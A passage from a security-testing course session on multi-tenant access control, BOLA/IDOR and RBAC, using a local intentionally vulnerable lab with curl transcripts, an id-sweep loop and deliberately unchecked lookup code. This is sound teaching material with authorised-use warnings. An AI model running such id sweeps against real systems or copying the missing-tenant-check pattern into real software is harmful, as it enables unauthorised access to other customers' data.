# Session 4: Multi-Tenant Access Control, RBAC and API Authorization (BOLA / BFLA)

<div style="display: flex; gap: 12px; flex-wrap: wrap; margin: 1.5rem 0 0.5rem 0;">
  <a href="/pdfs/sessions/security-testing-owasp/session-4-en.pdf" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M5 20h14v-2H5v2zm0-10h4V4h6v6h4l-7 7-7-7z"/></svg>View Course Material (PDF)</a>
  <a href="https://github.com/gdatcu/qualiadept-security-testing-owasp" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M12 2A10 10 0 0 0 2 12c0 4.42 2.87 8.17 6.84 9.5.5.08.66-.23.66-.5v-1.69c-2.77.6-3.36-1.34-3.36-1.34-.46-1.16-1.11-1.47-1.11-1.47-.91-.62.07-.6.07-.6 1 .07 1.53 1.03 1.53 1.03.87 1.52 2.34 1.07 2.91.83.09-.65.35-1.09.63-1.34-2.22-.25-4.55-1.11-4.55-4.92 0-1.11.38-2 1.03-2.71-.1-.25-.45-1.29.1-2.64 0 0 .84-.27 2.75 1.02.79-.22 1.65-.33 2.5-.33.85 0 1.71.11 2.5.33 1.91-1.29 2.75-1.02 2.75-1.02.55 1.35.2 2.39.1 2.64.65.71 1.03 1.6 1.03 2.71 0 3.82-2.34 4.66-4.57 4.91.36.31.69.92.69 1.85V21c0 .27.16.59.67.5C19.14 20.16 22 16.42 22 12A10 10 0 0 0 12 2z"/></svg>FinPulse Vulnerable/Secure Lab (GitHub)</a>
</div>

In Session 3 you checked **who** the user is: login, session, JWT. Now you check what they are allowed to do once they are in. It is the question the application asks itself on **every** request, dozens of times a minute: "May Alice read report 1043402?", "May Vera export all users?", "May anyone change their own role to `admin`?". In a **multi-tenant** SaaS application such as FinPulse, two competing companies (Org Alpha and Org Beta) share the same database and the same API. A single forgotten `tenantId` condition in one query turns an ordinary endpoint into a data leak between customers. The category is called **A01 Broken Access Control** and it is number 1 in the OWASP Top 10, in both the 2021 and the 2025 editions.

**By the end of this session you will be able to:**

- clearly separate **authentication** from **authorisation** and describe an access decision through its four elements: subject, action, object, context;
- build and read a **role–permission matrix** (RBAC) and an **authorisation matrix** identity × operation with the expected result in every cell;
- test **BOLA / IDOR** (OWASP API1:2023) on sequential ids (reports `1043401`–`1043406`) and on UUIDs (invoices), including sub-resources such as comments;
- test **BFLA** (API5:2023) on the `/api/v1/admin/*` routes, bypassing the UI and calling the API directly with a low role's token;
- test **mass assignment** (API3:2023, property-level authorisation) on `PATCH /api/v1/profile` and prove the real impact (role escalation, moving into another tenant);
- apply and verify a **404 vs 403 policy** that never confirms the existence of other customers' objects;
- design the tests with **equivalence classes** and **pairwise** (accounts × objects × methods) without missing the mandatory combinations;
- automate the matrix with **Postman/Newman**, **Playwright** and a **bash** script that can stop a CI build;
- write QualiAdept reports with **CVSS 4.0** for every finding and use an AI co-pilot without giving it real data or decisions.

::: danger ⚖️ Authorised environments only
Every request in this session goes **exclusively** to the local FinPulse lab (`http://localhost:3000` vulnerable, `http://localhost:3001` secure). Authorisation tests are technically very simple: you change a number in a URL. That is exactly why they are easy to do "out of curiosity" on a real site, and exactly why they are dangerous. A single `GET` with another customer's id, on a system you do not own, **is** unauthorised access to personal or financial data, with legal consequences, whatever the intent. On a real test environment you work **only** with the test accounts you received in writing, and the "foreign" ids belong to your own test accounts in the other tenant. In the lab, all companies, people, amounts and national id numbers are fictitious.
:::

> 💡 Did you know? In the OWASP Top 10:2021, **A01 Broken Access Control** moved up from position 5 to position 1. In the **2025** edition it stays at **number 1**, and **SSRF** (the former A10:2021) was merged into A01, because SSRF, too, is basically a server talked into accessing something the user is not allowed to access (you test SSRF in Session 7). In the **OWASP API Security Top 10 2023**, the same family takes three positions: **API1 BOLA**, **API3 BOPLA** (*Broken Object Property Level Authorization*, which includes mass assignment) and **API5 BFLA**. Commands shown with the `qa@finpulse-lab:~$` prompt are part of the course's `examples/s4/` scripts, run in the GitHub Actions pipeline in both modes; every output shown is the **real transcript** of that run (the `transcripts.yml` workflow, run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329303).

## Chapter 1: Authorisation – the tester's mental model 🧭

::: info 🧠 Perspective
In the Manual Testing course you tested "roles" as screens: the viewer user does not see the "Delete" button, so the test passes. In the automation courses (Python, Java/Kotlin) you wrote API tests that log in as admin and check the response. In Session 1 you drew FinPulse's trust boundaries, and the boundary between tenants was marked in red. Now you go past the screen and test exactly that boundary: the **server** decides, on every request, whether the verified identity may perform the requested action on the requested object.
:::

### 1.1 Four questions in a single decision

A request such as `GET /api/v1/reports/1043402` with Alice's token looks like one operation. For the server, it is a decision built from four pieces of information, each with its own trusted source:

![Fig. 1 — The authorisation decision: who · which action · on which object · in which context](/images/sessions/security-testing-owasp/sec_s4_en/fig01_authz_decision.png)
<span class="image-caption">**Fig. 1** — The authorisation decision: who · which action · on which object · in which context:</span>

- **The subject** is the verified identity: `sub=1001` from the signed token, with the role (`analyst`) and the tenant (`t-alpha`) read from the database. From Session 3 you already know what happens when the server trusts the role written in the token (FP-SEC-301).
- **The action** is given by the method and the route: `GET` reads, `PATCH` updates, `DELETE` deletes, `POST /admin/export` exports. The same route can have different rules for different methods.
- **The object** has its own attributes: the tenant it belongs to (`t-beta`), the owner (`ownerId: 2001`), the classification (`confidential`), the state.
- **The context** completes the decision: the channel (API or UI), the time, the tenant's subscription, the workflow state.
- **The takeaway:** the object id comes from the client and is, by definition, controlled by the attacker. The tenant and the role come **only** from the identity verified on the server. Every authorisation test actually checks whether the server keeps this separation.

### 1.2 A01 on the map of the standards we use

![Fig. 2 — A01 on the map: OWASP Top 10, API Top 10, ASVS 5.0, WSTG, CWE](/images/sessions/security-testing-owasp/sec_s4_en/fig02_a01_map.png)
<span class="image-caption">**Fig. 2** — A01 on the map: OWASP Top 10, API Top 10, ASVS 5.0, WSTG, CWE:</span>

- **OWASP Top 10:** A01:2021 *Broken Access Control* = A01:2025 *Broken Access Control* (same position, same name, with SSRF merged in 2025).
- **OWASP API Security Top 10 2023:** API1 BOLA, API3 BOPLA (mass assignment and excessive data exposure), API5 BFLA.
- **ASVS 5.0:** chapter **V8 Authorization**: documenting the rules (8.1), general design at function, object and field level (8.2), enforcing the decision on a trusted server layer (8.3).
- **WSTG:** the `WSTG-ATHZ` family: 01 path traversal (Session 6, with uploads), **02** bypassing the authorisation schema, **03** privilege escalation, **04** IDOR.
- **CWE:** CWE-639 (*Authorization Bypass Through User-Controlled Key*, BOLA), CWE-862 (*Missing Authorization*), CWE-863 (*Incorrect Authorization*), CWE-285 (*Improper Authorization*), CWE-915 (*Improperly Controlled Modification of Dynamically-Determined Object Attributes*, mass assignment), CWE-284 (the root of the family), CWE-200 (information exposure).
- **The takeaway:** put the full address in your reports. Developers search by CWE, auditors by ASVS, management by OWASP Top 10, and testers by WSTG.

### 1.3 Three families of defects: object, function, property

The OWASP API Security Top 10 2023 splits access control into three levels. You will test all three in FinPulse:

| Level | The server's question | The defect | FinPulse example |
|---|---|---|---|
| **Object** (API1 BOLA) | "Is this object yours?" | the tenant / owner check is missing | Alice reads report `1043402` of Org Beta |
| **Function** (API5 BFLA) | "May your role use this function?" | the role check on the route is missing | Vera (viewer) calls `GET /api/v1/admin/users` |
| **Property** (API3 BOPLA) | "May you read / write this field?" | the server accepts any field in the body (mass assignment) or returns extra fields | Alice sends `"role":"admin"` in `PATCH /profile` |

Besides these three, there are two terms you will meet in reports: **horizontal escalation** (access to the objects of a user at the same level, usually BOLA) and **vertical escalation** (access to the functions of a higher role, usually BFLA or mass assignment on the role).

### 1.4 Where isolation breaks: multi-tenant models

![Fig. 3 — Three multi-tenant models and where the isolation risk sits](/images/sessions/security-testing-owasp/sec_s4_en/fig03_tenant_models.png)
<span class="image-caption">**Fig. 3** — Three multi-tenant models and where the isolation risk sits:</span>

- **Silo** (one database per tenant): isolation is strong, and the risk moves into configuration: wrong connection routing, a backup restored into another customer's database, a job that iterates over all databases.
- **Bridge** (same database, separate schemas): the risk is the wrong schema (`search_path` set once and "forgotten" on a connection reused from the pool), migrations and reports that join schemas.
- **Pool** (same table, `tenantId` column): the cheapest and most common model in SaaS, used by FinPulse too. Isolation depends on **every** query: a single forgotten `WHERE tenantId = ?` clause, in a single endpoint, is enough.
- **The takeaway for QA:** the basic test is the same in all three models: **two accounts from two different tenants**, each trying the other's objects. Only the places where you look for the defect differ.

![Photo 1 — Mailboxes of an apartment building](/images/sessions/security-testing-owasp/photos/sec_s4_mailboxes.jpg)
<span class="image-caption">**Photo 1** — The mailboxes of an apartment building in Kent, Washington. It is the best picture of the "pool" model: all residents use the same panel, the mail carrier can open every box, and each resident has a key only to their own. If a single lock opens two boxes, isolation is broken, even though the panel looks perfect. Source: Steven Pavlov, Wikimedia Commons, licence CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:Kent,_WA_%E2%80%94_Apartment_Mailboxes_(2019-01-15)_01.jpg).</span>

::: tip 💡 QualiAdept Analogy: The hotel reception
The hotel key card (the session from Session 3) proves you are a guest. It says nothing about **which** doors it opens. A correct system programmes the card for your room (object), for the gym included in your package (function) and for nothing else. BOLA means the same card also opens room 1043402 just because you tried the handle. BFLA means it opens the "Staff only" service door because the door has no reader, only a sign. And mass assignment means you fill in the form at reception yourself, write *Presidential suite* under "room type", and the receptionist types it into the system without looking.
:::

### 1.5 The FinPulse role–permission matrix

Before you test, you need the **expected result**. For authorisation, the expected result is a written policy, and its most compact form is the role–permission matrix. For FinPulse, the documented policy of the secure mode looks like this:

![Fig. 4 — FinPulse role–permission matrix (documented policy)](/images/sessions/security-testing-owasp/sec_s4_en/fig04_rbac_matrix.png)
<span class="image-caption">**Fig. 4** — FinPulse role–permission matrix (documented policy):</span>

- **viewer** (Vera) reads the list and the internal reports, her own order, and edits her `displayName` and `phone`; she does not read `confidential` reports, does not comment and has no administration function.
- **analyst** (Alice, Bob) additionally has the confidential reports and the comments; still no administration functions.
- **admin** (Andrei, the `admin_user` account) also has the user list, deletion and export, **but only in their own tenant**.
- **Nobody**, not even the admin, can change their own role, tenant, credit limit or "verified" flag through `PATCH /profile`.
- **The takeaway:** a matrix without a "tenant" column is incomplete. In multi-tenant systems, every permission implicitly ends with "…in your tenant".

> 💡 Did you know? The idea of the access matrix dates from 1971, from **Butler Lampson**'s paper *Protection*: rows for subjects, columns for objects, rights in the cells. The RBAC model (*Role-Based Access Control*), which groups permissions into roles, was formalised at NIST by David Ferraiolo and Richard Kuhn in 1992 and became the ANSI INCITS 359 standard in 2004. The matrix in Fig. 4 is, therefore, a tool more than fifty years old, applied to a modern API.

![Photo 2 — Butler Lampson, Turing Award laureate (1992)](/images/sessions/security-testing-owasp/photos/sec_s4_lampson.jpg)
<span class="image-caption">**Photo 2** — Butler Lampson, Turing Award laureate in 1992, photographed in 2012. In 1971 he described the access matrix (subjects × objects × rights), the basis of every authorisation model in use today, from file permissions to RBAC and cloud policies. Source: orcmid (Flickr), Wikimedia Commons, licence CC BY 2.0 (https://commons.wikimedia.org/wiki/File:2012-06-15_1992_Turing_Laureate_Butler_Lampson.jpg).</span>

### 1.6 Lab: the baseline, before any attack

Every authorisation test starts with a **baseline**: who each account is, in which tenant, with which role, and what it **legitimately** sees. Without it, you cannot tell whether a `200` response is a bug or the correct behaviour.

::: info 🧪 FinPulse Lab: the baseline, vulnerable vs. secure
The script `s4_01_baseline.sh` logs in with all four accounts, prints the `id`, role and tenant from `GET /api/v1/profile` for each, then the report list seen by Alice, Bob and Vera. Token values (kept in variables) differ on every run; the codes, bodies and sizes are deterministic. The lab's seed data is partly in Romanian; the strings you will meet in the outputs are "Board pack Org Alpha – confidențial" [Board pack Org Alpha – confidential] and "Draft – nu distribui în afara Org Beta." [Draft – do not distribute outside Org Beta.].

```console
qa@finpulse-lab:~$ ALICE=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  BOB=$(login bob@beta.finpulse.test 'Beta#2026')

qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026'); \
  ADMIN=$(login admin@alpha.finpulse.test 'Admin#2026')

qa@finpulse-lab:~$ for u in ALICE BOB VERA ADMIN; do printf '%-6s ' "$u"; curl -s \
  "http://localhost:3000/api/v1/profile" -H "Authorization: Bearer ${!u}" | sed -E \
  's/.*"id":([0-9]+).*"role":"([a-z]+)","tenantId":"([a-z-]+)".*/\1 \2 \3/'; echo; \
  done
ALICE  1001 analyst t-alpha
BOB    2001 analyst t-beta
VERA   1003 viewer t-alpha
ADMIN  1002 admin t-alpha

qa@finpulse-lab:~$ curl -s "http://localhost:3000/api/v1/reports" -H \
  "Authorization: Bearer $ALICE" | grep -oE \
  '"id":[0-9]+,"tenantId":"[a-z-]+"|"total":[0-9]+'
"id":1043401,"tenantId":"t-alpha"
"id":1043403,"tenantId":"t-alpha"
"id":1043405,"tenantId":"t-alpha"
"total":3

qa@finpulse-lab:~$ curl -s "http://localhost:3000/api/v1/reports" -H \
  "Authorization: Bearer $BOB" | grep -oE \
  '"id":[0-9]+,"tenantId":"[a-z-]+"|"total":[0-9]+'
"id":1043402,"tenantId":"t-beta"
"id":1043404,"tenantId":"t-beta"
"id":1043406,"tenantId":"t-beta"
"total":3

qa@finpulse-lab:~$ curl -s "http://localhost:3000/api/v1/reports" -H \
  "Authorization: Bearer $VERA" | grep -oE '"id":[0-9]+|"classification":"[a-z]+"' \
  | paste -d' ' - -
"id":1043401 "classification":"internal"
"id":1043403 "classification":"internal"
"id":1043405 "classification":"confidential"
```

The same requests against the secure mode:

```console
qa@finpulse-lab:~$ ALICE=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  BOB=$(login bob@beta.finpulse.test 'Beta#2026')

qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026'); \
  ADMIN=$(login admin@alpha.finpulse.test 'Admin#2026')

qa@finpulse-lab:~$ for u in ALICE BOB VERA ADMIN; do printf '%-6s ' "$u"; curl -s \
  "http://localhost:3001/api/v1/profile" -H "Authorization: Bearer ${!u}" | sed -E \
  's/.*"id":([0-9]+).*"role":"([a-z]+)","tenantId":"([a-z-]+)".*/\1 \2 \3/'; echo; \
  done
ALICE  1001 analyst t-alpha
BOB    2001 analyst t-beta
VERA   1003 viewer t-alpha
ADMIN  1002 admin t-alpha

qa@finpulse-lab:~$ curl -s "http://localhost:3001/api/v1/reports" -H \
  "Authorization: Bearer $ALICE" | grep -oE \
  '"id":[0-9]+,"tenantId":"[a-z-]+"|"total":[0-9]+'
"id":1043401,"tenantId":"t-alpha"
"id":1043403,"tenantId":"t-alpha"
"id":1043405,"tenantId":"t-alpha"
"total":3

qa@finpulse-lab:~$ curl -s "http://localhost:3001/api/v1/reports" -H \
  "Authorization: Bearer $BOB" | grep -oE \
  '"id":[0-9]+,"tenantId":"[a-z-]+"|"total":[0-9]+'
"id":1043402,"tenantId":"t-beta"
"id":1043404,"tenantId":"t-beta"
"id":1043406,"tenantId":"t-beta"
"total":3

qa@finpulse-lab:~$ curl -s "http://localhost:3001/api/v1/reports" -H \
  "Authorization: Bearer $VERA" | grep -oE '"id":[0-9]+|"classification":"[a-z]+"' \
  | paste -d' ' - -
"id":1043401 "classification":"internal"
"id":1043403 "classification":"internal"
```

- **The identities:** ALICE `1001 analyst t-alpha`, BOB `2001 analyst t-beta`, VERA `1003 viewer t-alpha`, ADMIN `1002 admin t-alpha`, identical in both modes. This is the table you paste at the top of every authorisation report.
- **The lists:** Alice sees `1043401`, `1043403`, `1043405` (`total: 3`), Bob sees `1043402`, `1043404`, `1043406`. The list is filtered correctly by tenant **in both modes**. It is a classic trap: the team tests the list, sees it is correct and assumes the detail route (`/reports/:id`) is protected too. Chapter 2 shows that it is not.
- **Vera and the classification:** in vulnerable mode, Vera's list also contains `1043405` with `"classification":"confidential"`. The policy in Fig. 4 says a viewer does not read confidential reports, and the detail (`GET /reports/1043405`) blocks her with `403` in secure mode (you see it in Chapter 3); yet the list used to show her the title ("Board pack Org Alpha – confidențial" [confidential]), the period and the amount, because the list and the detail applied different rules. This is **FP-SEC-408**: we **found** it while writing this session, **reported** it to the lab team, it was **fixed** in secure mode (lab v3) and the **retest passed**: in the secure transcript above, Vera's list contains only `1043401` and `1043403`. The full story, with the retest, is in 8.1.
:::

::: warning 🕵️ Tester's Eye: An identity table at the start of every test
Before any authorisation test, fill in a table with five columns: alias (`tenantA_user`), numeric id (`1001`), tenant (`t-alpha`), role (`analyst`) and a "signature" object for each account (report `1043401` for Alice, `1043402` for Bob, invoice `b7e1d9a4-…` for Bob). With this table, anyone on the team can reproduce any cell of the authorisation matrix. In Postman, the table becomes collection variables (`token_alice`, `token_bob`); in Playwright, it becomes the `USERS` object in `security-tests/lib/fixtures.ts`. Without it, reports shrink to "I changed the id and it worked", and the developer cannot reproduce anything.
:::

## Chapter 2: BOLA on sequential ids – reports 1043401–1043406 🔢

::: info 🧠 Perspective
In Session 1 you found, in the Attack Surface Matrix, the route `GET /api/v1/reports/:id` with consecutive numeric ids and noted it as "target no. 1 for IDOR". In Session 2 you saw that a malformed id (`abc`) produces a stack trace. Now you test exactly what the map promised: whether an analyst from Org Alpha can read Org Beta's reports by changing a single number. It is the most frequently reported vulnerability type in API bug bounty programmes and, usually, the first one an attentive tester finds.
:::

### 2.1 Anatomy of a BOLA

BOLA (*Broken Object Level Authorization*), classically called **IDOR** (*Insecure Direct Object Reference*), happens when the server receives an object identifier from the client and uses it **without** checking that the object belongs to the identity that made the request.

![Fig. 5 — BOLA as a sequence: the same request, two queries](/images/sessions/security-testing-owasp/sec_s4_en/fig05_bola_sequence.png)
<span class="image-caption">**Fig. 5** — BOLA as a sequence: the same request, two queries:</span>

- **The vulnerable mode** looks the report up by id only (`state.reports.find((r) => r.id === Number(rawId))` in `lab/src/routes/reports.js`). If the report exists, it is returned, whoever owns it.
- **The secure mode** looks it up by id **and** compares `report.tenantId` with `req.user.tenantId`, the tenant loaded from the database for the verified identity. If they differ, it answers `404`, exactly as for a report that does not exist.
- **Notice** that authentication works flawlessly in both modes (`requireAuth` rejects requests without a token). BOLA is not an authentication problem: it is a check that is missing **after** authentication.

The code that makes the difference, copied from the lab (simplified):

```javascript
// lab/src/routes/reports.js – the access decision for GET /api/v1/reports/:id
function getReport(rawId, user) {
  if (!SECURE) {
    const report = state.reports.find((r) => r.id === Number(rawId)); // no tenant check → BOLA
    return report ? { report } : { status: 404 };
  }
  if (!/^\d{1,10}$/.test(String(rawId))) return { status: 400 };
  const report = state.reports.find((r) => r.id === Number(rawId));
  if (!report || report.tenantId !== user.tenantId) return { status: 404 }; // do not confirm existence
  if (report.classification === 'confidential' && !hasRole(user, 'analyst')) return { status: 403 };
  return { report };
}
```

### 2.2 Lab: Alice, Bob and each other's reports

::: info 🧪 FinPulse Lab: BOLA on reports, vulnerable vs. secure
The script `s4_02_bola_reports.sh` requests, with Alice's token, her own report `1043401` and Org Beta's report `1043402`, then, with Bob's token, Alice's report; it also tries the `/comments` sub-resource of the Org Beta report and a non-existent id, `9999999`, as a reference.

```console
qa@finpulse-lab:~$ ALICE=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  BOB=$(login bob@beta.finpulse.test 'Beta#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/reports/1043401" -H "Authorization: Bearer $ALICE"
{"id":1043401,"tenantId":"t-alpha","ownerId":1001,"title":"Cash-flow Q3 2026 – Org Alpha
","classification":"internal","period":"2026-Q3","totalAmount":184250.75,"currency":"EUR
","createdAt":"2026-10-05T09:12:00Z","tenantName":"Org Alpha SRL"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/reports/1043402" -H "Authorization: Bearer $ALICE"
{"id":1043402,"tenantId":"t-beta","ownerId":2001,"title":"Cash-flow Q3 2026 – Org Beta",
"classification":"confidential","period":"2026-Q3","totalAmount":96410.2,"currency":"EUR
","createdAt":"2026-10-06T08:40:00Z","tenantName":"Org Beta SA"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/reports/1043401" -H "Authorization: Bearer $BOB"
{"id":1043401,"tenantId":"t-alpha","ownerId":1001,"title":"Cash-flow Q3 2026 – Org Alpha
","classification":"internal","period":"2026-Q3","totalAmount":184250.75,"currency":"EUR
","createdAt":"2026-10-05T09:12:00Z","tenantName":"Org Alpha SRL"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/reports/1043402/comments" -H \
  "Authorization: Bearer $ALICE"
{"items":[{"id":3,"reportId":1043402,"authorId":2001,"body":"Draft – nu distribui în afa
ra Org Beta.","createdAt":"2026-10-06T09:00:00Z","authorName":"Bob Marinescu"}],"total":
1}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/reports/9999999" -H "Authorization: Bearer $ALICE"
{"error":"not_found","message":"Resource not found"}
HTTP 404
```

The same requests against the secure mode:

```console
qa@finpulse-lab:~$ ALICE=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  BOB=$(login bob@beta.finpulse.test 'Beta#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/reports/1043401" -H "Authorization: Bearer $ALICE"
{"id":1043401,"tenantId":"t-alpha","ownerId":1001,"title":"Cash-flow Q3 2026 – Org Alpha
","classification":"internal","period":"2026-Q3","totalAmount":184250.75,"currency":"EUR
","createdAt":"2026-10-05T09:12:00Z","tenantName":"Org Alpha SRL"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/reports/1043402" -H "Authorization: Bearer $ALICE"
{"error":"not_found","message":"Resource not found"}
HTTP 404

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/reports/1043401" -H "Authorization: Bearer $BOB"
{"error":"not_found","message":"Resource not found"}
HTTP 404

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/reports/1043402/comments" -H \
  "Authorization: Bearer $ALICE"
{"error":"not_found","message":"Resource not found"}
HTTP 404

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/reports/9999999" -H "Authorization: Bearer $ALICE"
{"error":"not_found","message":"Resource not found"}
HTTP 404
```

- **The own report** (`1043401` for Alice) answers `200` in both modes. It is the control test: if it failed, you would not have an authorisation bug but a broken test setup.
- **The foreign report:** in vulnerable mode, Alice gets `200` with report `1043402` "Cash-flow Q3 2026 – Org Beta", `confidential`, `96410.2 EUR`, and Bob gets Alice's report just as easily. BOLA works **in both directions**, so it is not a wrong rule for one tenant: the check is missing altogether. In secure mode, both requests return `404 {"error":"not_found","message":"Resource not found"}`.
- **The sub-resource:** `GET /reports/1043402/comments` shows Alice Bob's internal comment ("Draft – nu distribui în afara Org Beta.", i.e. "Draft – do not distribute outside Org Beta."). Sub-resources (comments, attachments, history, PDF export) very often inherit the parent's bug or, worse, have their own handler without the check. In FinPulse, both routes use the same `getReport` function, so they are fixed together.
- **The non-existent id** returns `404` with the same body in both modes. In secure mode, the response for the Org Beta report is **identical** to the one for `9999999`: an attacker does not even learn that the report exists. We come back to this policy in Chapter 3.
:::

::: warning 🕵️ Tester's Eye: The id is not only in the URL
BOLA does not only mean `/reports/{id}`. Look for object identifiers in **every** place the client can send them and test each one with an id from the other tenant: in the path (`/reports/1043402`), in the query string (`?reportId=1043402`, `?accountId=`), in the body (`{"invoiceId":"…"}`), in headers (`X-Tenant-Id`, `X-Account`), in cookies, in GraphQL arguments (`report(id: 1043402)`), in file names (`/exports/1043402.pdf`) and in the "hidden" ids of forms. A header such as `X-Tenant-Id` sent by the frontend is the most dangerous one: if the server trusts it, the tenant no longer comes from the identity but from the request.
:::

### 2.3 The sweep: what an account learns from status codes alone

An attacker does not know in advance which ids exist. They walk through them. With sequential ids, a range of a few hundred numbers around their own report is enough, and the response to each request says something, even when it contains no data.

::: info 🧪 FinPulse Lab: sweeping the range 1043400–1043407
The script `s4_03_id_sweep.sh` requests reports `1043400`…`1043407` one by one with Alice's token and then with Vera's, printing the status code and, when present, the tenant and the classification.

```console
qa@finpulse-lab:~$ ALICE=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  VERA=$(login vera@alpha.finpulse.test 'Viewer#2026')

qa@finpulse-lab:~$ WHO=$ALICE; for id in $(seq 1043400 1043407); do code=$(curl -s \
  -o "$R" -w '%{http_code}' "http://localhost:3000/api/v1/reports/$id" -H \
  "Authorization: Bearer $WHO"); printf '%s  HTTP %s  %s\n' "$id" "$code" \
  "$(grep -oE '"tenantId":"[a-z-]+"|"classification":"[a-z]+"' "$R" | paste -sd' ' -)"; \
  done
1043400  HTTP 404
1043401  HTTP 200  "tenantId":"t-alpha" "classification":"internal"
1043402  HTTP 200  "tenantId":"t-beta" "classification":"confidential"
1043403  HTTP 200  "tenantId":"t-alpha" "classification":"internal"
1043404  HTTP 200  "tenantId":"t-beta" "classification":"confidential"
1043405  HTTP 200  "tenantId":"t-alpha" "classification":"confidential"
1043406  HTTP 200  "tenantId":"t-beta" "classification":"internal"
1043407  HTTP 404

qa@finpulse-lab:~$ WHO=$VERA; for id in $(seq 1043400 1043407); do code=$(curl -s \
  -o "$R" -w '%{http_code}' "http://localhost:3000/api/v1/reports/$id" -H \
  "Authorization: Bearer $WHO"); printf '%s  HTTP %s  %s\n' "$id" "$code" \
  "$(grep -oE '"tenantId":"[a-z-]+"|"classification":"[a-z]+"' "$R" | paste -sd' ' -)"; \
  done
1043400  HTTP 404
1043401  HTTP 200  "tenantId":"t-alpha" "classification":"internal"
1043402  HTTP 200  "tenantId":"t-beta" "classification":"confidential"
1043403  HTTP 200  "tenantId":"t-alpha" "classification":"internal"
1043404  HTTP 200  "tenantId":"t-beta" "classification":"confidential"
1043405  HTTP 200  "tenantId":"t-alpha" "classification":"confidential"
1043406  HTTP 200  "tenantId":"t-beta" "classification":"internal"
1043407  HTTP 404
```

The same requests against the secure mode:

```console
qa@finpulse-lab:~$ ALICE=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  VERA=$(login vera@alpha.finpulse.test 'Viewer#2026')

qa@finpulse-lab:~$ WHO=$ALICE; for id in $(seq 1043400 1043407); do code=$(curl -s \
  -o "$R" -w '%{http_code}' "http://localhost:3001/api/v1/reports/$id" -H \
  "Authorization: Bearer $WHO"); printf '%s  HTTP %s  %s\n' "$id" "$code" \
  "$(grep -oE '"tenantId":"[a-z-]+"|"classification":"[a-z]+"' "$R" | paste -sd' ' -)"; \
  done
1043400  HTTP 404
1043401  HTTP 200  "tenantId":"t-alpha" "classification":"internal"
1043402  HTTP 404
1043403  HTTP 200  "tenantId":"t-alpha" "classification":"internal"
1043404  HTTP 404
1043405  HTTP 200  "tenantId":"t-alpha" "classification":"confidential"
1043406  HTTP 404
1043407  HTTP 404

qa@finpulse-lab:~$ WHO=$VERA; for id in $(seq 1043400 1043407); do code=$(curl -s \
  -o "$R" -w '%{http_code}' "http://localhost:3001/api/v1/reports/$id" -H \
  "Authorization: Bearer $WHO"); printf '%s  HTTP %s  %s\n' "$id" "$code" \
  "$(grep -oE '"tenantId":"[a-z-]+"|"classification":"[a-z]+"' "$R" | paste -sd' ' -)"; \
  done
1043400  HTTP 404
1043401  HTTP 200  "tenantId":"t-alpha" "classification":"internal"
1043402  HTTP 404
1043403  HTTP 200  "tenantId":"t-alpha" "classification":"internal"
1043404  HTTP 404
1043405  HTTP 403
1043406  HTTP 404
1043407  HTTP 404
```

- **Vulnerable:** eight requests are enough for Alice to discover **all** six reports of the platform, including Org Beta's payroll (`1043404`, `confidential`). Vera, with the lowest role, sees just as much: in vulnerable mode neither the tenant, nor the role, nor the classification matters.
- **Secure:** Alice sees only Org Alpha's reports; Org Beta's ids (`1043402`, `1043404`, `1043406`) cannot be told apart from the non-existent ones (`1043400`, `1043407`). Vera additionally gets `403` for `1043405`: same tenant, insufficient role for the `confidential` classification.
- **What should appear in the logs:** dozens of consecutive `404`s from the same account, on consecutive ids, are a classic enumeration pattern. Detecting it (alert, per-account rate limiting) belongs to A09 (Session 8), but it is worth mentioning in the report as a missing **compensating control**.
:::

::: danger ⚖️ Authorised environments only
The sweep above has eight requests against a local lab. On a real system, a `for` loop over a range of ids is exactly how the incidents in the Bonus Chapter happened (First American, McHire). Even on your own company's staging, you sweep **only** small ranges agreed with the team and stop at the first proof: a single foreign object returned is enough for the report. We do not download "everything we can" to prove the impact.
:::

![Photo 3 — The entrance to a bank's safe deposit room](/images/sessions/security-testing-owasp/photos/sec_s4_deposit.jpg)
<span class="image-caption">**Photo 3** — The entrance to a bank's safe deposit room. The vault door and the gate are authentication: they let you into the room. Each box, however, has its own key, and the bank opens it only together with the holder. BOLA is a vault room where, once you are inside, any key opens any box. Source: ArnoldReinhold, Wikimedia Commons, licence CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:Safe_deposit_boxes.agr.jpg).</span>

::: warning 🐞 QualiAdept Vulnerability Report
**FP-SEC-401 – BOLA: any authenticated user reads another tenant's financial reports through `GET /api/v1/reports/:id` (sequential ids)**

| Field | Value |
|---|---|
| Classification | OWASP A01:2021 Broken Access Control / A01:2025 Broken Access Control · API1:2023 Broken Object Level Authorization · CWE-639 Authorization Bypass Through User-Controlled Key · WSTG-ATHZ-04 · ASVS 5.0 V8 (8.2) |
